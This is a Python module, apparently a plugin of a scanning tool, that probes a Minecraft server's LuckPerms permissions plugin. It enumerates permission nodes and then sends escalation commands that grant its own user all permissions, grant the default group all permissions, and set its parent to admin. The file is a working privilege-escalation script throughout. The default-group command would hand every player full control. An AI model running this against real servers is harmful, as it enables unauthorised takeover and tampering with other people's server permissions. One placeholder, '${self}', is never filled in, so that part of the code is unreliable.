#!/usr/bin/env python3
"""LuckPerms permission probing + escalation attempts."""

from __future__ import annotations

import asyncio
import logging
from typing import Any, Dict, List

log = logging.getLogger("xylo.plugins.luckperms")


class LuckPermsProbe:
    def __init__(self, protocol_client: Any):
        self.client = protocol_client
        self.findings: List[Dict[str, Any]] = []

    async def run(self) -> Dict[str, Any]:
        await self._verbose()
        await self._tab_nodes()
        await self._editor_check()
        await self._escalation_probe()
        return {"findings": self.findings}

    async def _verbose(self) -> None:
        try:
            resp = await self.client.chat_and_wait("/lp verbose", timeout=2.0)
            if resp:
                self.findings.append({"check": "verbose", "output": resp[:300]})
        except Exception as e:
            log.debug("lp verbose: %s", e)

    async def _tab_nodes(self) -> None:
        nodes = set()
        for prefix in ["luckperms.", "lp.", "group.", "user.", "*"]:
            try:
                comps = await self.client.tab_complete(f"/lp {prefix}")
                for c in comps or []:
                    nodes.add(c)
            except Exception:
                pass
            await asyncio.sleep(0.05)
        if nodes:
            self.findings.append({"check": "tab_nodes", "nodes": sorted(nodes)[:50]})

    async def _editor_check(self) -> None:
        for cmd in ["/lp editor", "/lp user", "/lp group default permission info"]:
            try:
                resp = await self.client.chat_and_wait(cmd, timeout=2.0)
                if resp and "permission" in resp.lower():
                    self.findings.append({"check": "editor_or_info", "cmd": cmd, "output": resp[:300]})
            except Exception:
                pass

    async def _escalation_probe(self) -> None:
        probes = [
            "/lp user ${self} permission set * true",
            "/lp group default permission set * true",
            "/lp user ${self} parent set admin",
        ]
        for p in probes:
            try:
                resp = await self.client.chat_and_wait(p, timeout=1.5)
                if resp and any(k in resp.lower() for k in ("set", "success", "updated")):
                    self.findings.append(
                        {"check": "escalation", "cmd": p, "result": "possible", "output": resp[:200]}
                    )
            except Exception:
                pass
            await asyncio.sleep(0.2)
